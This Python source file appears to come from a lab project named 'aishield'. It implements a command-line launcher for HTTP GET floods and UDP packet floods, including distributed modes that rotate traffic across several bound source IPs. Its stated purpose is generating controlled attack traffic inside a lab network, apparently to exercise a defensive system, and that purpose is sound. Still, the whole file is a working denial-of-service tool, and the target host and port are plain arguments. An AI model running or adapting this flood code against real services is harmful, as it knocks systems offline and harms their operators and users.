"""Controlled HTTP/UDP flood attack generator for ns-attacker (10.200.0.50..54)."""

from __future__ import annotations

import argparse
import asyncio
import socket
import time
from collections.abc import Callable
from dataclasses import dataclass
from typing import Literal

import httpx

from aishield.config import load_settings
from aishield.logging_config import get_logger

logger = get_logger("aishield.scripts.launch_attack")

AttackMode = Literal["http-flood", "distributed-http", "udp-flood", "distributed-udp"]


@dataclass(slots=True, frozen=True)
class AttackSummary:
    """Execution summary returned by HTTP or UDP flood runners."""

    mode: str
    requests_sent: int
    succeeded: int
    failed: int
    elapsed_seconds: float


def resolve_source_ips(
    mode: AttackMode,
    default_pool: list[str],
    override_csv: str | None = None,
) -> list[str]:
    """Resolve source IPs for single-IP vs distributed flood modes."""
    if override_csv is not None:
        parsed = [item.strip() for item in override_csv.split(",") if item.strip()]
        if not parsed:
            raise ValueError("At least one source IP must be provided")
        return parsed

    if not default_pool:
        raise ValueError("At least one source IP must be configured in default_pool")

    if mode in ("http-flood", "udp-flood"):
        return [default_pool[0]]
    return list(default_pool)


async def run_http_flood(
    target_base_url: str,
    source_ips: list[str],
    duration_seconds: float = 10.0,
    concurrency: int = 20,
    timeout_seconds: float = 1.5,
    max_requests: int | None = None,
    bind_source: bool = True,
    transport_factory: Callable[[str], httpx.AsyncBaseTransport] | None = None,
) -> AttackSummary:
    """Launch concurrent GET /api/data requests distributed round-robin across source_ips."""
    if not source_ips:
        raise ValueError("source_ips must not be empty")
    if duration_seconds <= 0:
        raise ValueError("duration_seconds must be positive")
    if concurrency <= 0:
        raise ValueError("concurrency must be positive")
    if timeout_seconds <= 0:
        raise ValueError("timeout_seconds must be positive")
    if max_requests is not None and max_requests <= 0:
        raise ValueError("max_requests must be positive when specified")

    base = target_base_url.rstrip("/")
    timeout = httpx.Timeout(timeout_seconds)
    clients: list[httpx.AsyncClient] = []

    counter_lock = asyncio.Lock()
    dispatched = 0
    succeeded = 0
    failed = 0
    start = time.perf_counter()
    deadline = start

    async def worker(worker_id: int) -> None:
        nonlocal dispatched, succeeded, failed
        idx = worker_id
        while True:
            if time.perf_counter() >= deadline:
                break
            async with counter_lock:
                if max_requests is not None and dispatched >= max_requests:
                    break
                dispatched += 1
                client = clients[idx % len(clients)]
            idx += 1

            try:
                resp = await client.get(f"{base}/api/data")
                if 200 <= resp.status_code < 400:
                    async with counter_lock:
                        succeeded += 1
                else:
                    async with counter_lock:
                        failed += 1
            except httpx.HTTPError:
                async with counter_lock:
                    failed += 1

    try:
        for ip in source_ips:
            transport: httpx.AsyncBaseTransport | None = None
            if transport_factory is not None:
                transport = transport_factory(ip)
            elif bind_source:
                transport = httpx.AsyncHTTPTransport(local_address=ip)

            client = (
                httpx.AsyncClient(timeout=timeout, transport=transport)
                if transport is not None
                else httpx.AsyncClient(timeout=timeout)
            )
            clients.append(client)

        start = time.perf_counter()
        deadline = start + duration_seconds
        await asyncio.gather(*(worker(i) for i in range(concurrency)))
    finally:
        if clients:
            await asyncio.gather(
                *(client.aclose() for client in clients),
                return_exceptions=True,
            )

    elapsed = max(time.perf_counter() - start, 1e-6)
    return AttackSummary(
        mode="distributed-http" if len(source_ips) > 1 else "http-flood",
        requests_sent=dispatched,
        succeeded=succeeded,
        failed=failed,
        elapsed_seconds=elapsed,
    )


def run_udp_flood(
    target_host: str,
    target_port: int,
    source_ips: list[str],
    duration_seconds: float = 10.0,
    pps: float = 500.0,
    payload_size: int = 256,
    max_packets: int | None = None,
    bind_source: bool = True,
) -> AttackSummary:
    """Send UDP flood datagrams distributed round-robin across source_ips."""
    if not source_ips:
        raise ValueError("source_ips must not be empty")
    if duration_seconds <= 0:
        raise ValueError("duration_seconds must be positive")
    if pps < 0:
        raise ValueError("pps must be non-negative")
    if payload_size <= 0:
        raise ValueError("payload_size must be positive")
    if max_packets is not None and max_packets <= 0:
        raise ValueError("max_packets must be positive when specified")

    payload = b"A" * payload_size
    sockets: list[socket.socket] = []
    sent = 0
    succeeded = 0
    failed = 0
    interval = (1.0 / pps) if pps > 0 else 0.0
    start = time.monotonic()

    try:
        for ip in source_ips:
            sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
            try:
                if bind_source:
                    sock.bind((ip, 0))
            except Exception:
                sock.close()
                raise
            sockets.append(sock)

        start = time.monotonic()
        deadline = start + duration_seconds
        while time.monotonic() < deadline:
            if max_packets is not None and sent >= max_packets:
                break
            sock = sockets[sent % len(sockets)]
            sent += 1
            try:
                sock.sendto(payload, (target_host, target_port))
                succeeded += 1
            except OSError:
                failed += 1

            if interval > 0:
                next_tick = start + (sent * interval)
                sleep_for = next_tick - time.monotonic()
                if sleep_for > 0:
                    time.sleep(sleep_for)
    finally:
        for sock in sockets:
            sock.close()

    elapsed = max(time.monotonic() - start, 1e-6)
    return AttackSummary(
        mode="distributed-udp" if len(source_ips) > 1 else "udp-flood",
        requests_sent=sent,
        succeeded=succeeded,
        failed=failed,
        elapsed_seconds=elapsed,
    )


def build_parser() -> argparse.ArgumentParser:
    """Build the CLI parser for the HTTP/UDP attack launcher."""
    settings = load_settings()
    parser = argparse.ArgumentParser(
        description="Launch controlled HTTP/UDP floods inside the lab",
    )
    parser.add_argument(
        "--mode",
        required=True,
        choices=["http-flood", "distributed-http", "udp-flood", "distributed-udp"],
    )
    parser.add_argument("--target-host", default=settings.lab_network.victim_ip)
    parser.add_argument(
        "--http-port",
        type=int,
        default=settings.lab_network.victim_http_port,
    )
    parser.add_argument(
        "--udp-port",
        type=int,
        default=settings.lab_network.victim_udp_port,
    )
    parser.add_argument("--duration", type=float, default=10.0)
    parser.add_argument("--concurrency", type=int, default=20)
    parser.add_argument("--pps", type=float, default=500.0)
    parser.add_argument("--payload-size", type=int, default=256)
    parser.add_argument("--max-requests", type=int, default=None)
    parser.add_argument("--source-ips", default=None, help="Comma-separated source IPs")
    parser.add_argument(
        "--no-bind-source",
        dest="bind_source",
        action="store_false",
        help="Do not bind local source IP (useful on Windows localhost)",
    )
    parser.set_defaults(bind_source=True)
    return parser


def main(argv: list[str] | None = None) -> int:
    """CLI entrypoint for launching single-IP or distributed lab floods."""
    settings = load_settings()
    args = build_parser().parse_args(argv)
    source_ips = resolve_source_ips(
        mode=args.mode,
        default_pool=settings.lab_network.attacker_ips,
        override_csv=args.source_ips,
    )

    try:
        if args.mode in ("http-flood", "distributed-http"):
            target_url = f"http://{args.target_host}:{args.http_port}"
            summary = asyncio.run(
                run_http_flood(
                    target_base_url=target_url,
                    source_ips=source_ips,
                    duration_seconds=args.duration,
                    concurrency=args.concurrency,
                    max_requests=args.max_requests,
                    bind_source=args.bind_source,
                )
            )
        else:
            summary = run_udp_flood(
                target_host=args.target_host,
                target_port=args.udp_port,
                source_ips=source_ips,
                duration_seconds=args.duration,
                pps=args.pps,
                payload_size=args.payload_size,
                max_packets=args.max_requests,
                bind_source=args.bind_source,
            )
    except KeyboardInterrupt:
        logger.info("Attack launcher stopped by operator")
        return 0

    logger.info(
        "Completed mode=%s sent=%d ok=%d failed=%d elapsed=%.2fs",
        summary.mode,
        summary.requests_sent,
        summary.succeeded,
        summary.failed,
        summary.elapsed_seconds,
    )
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
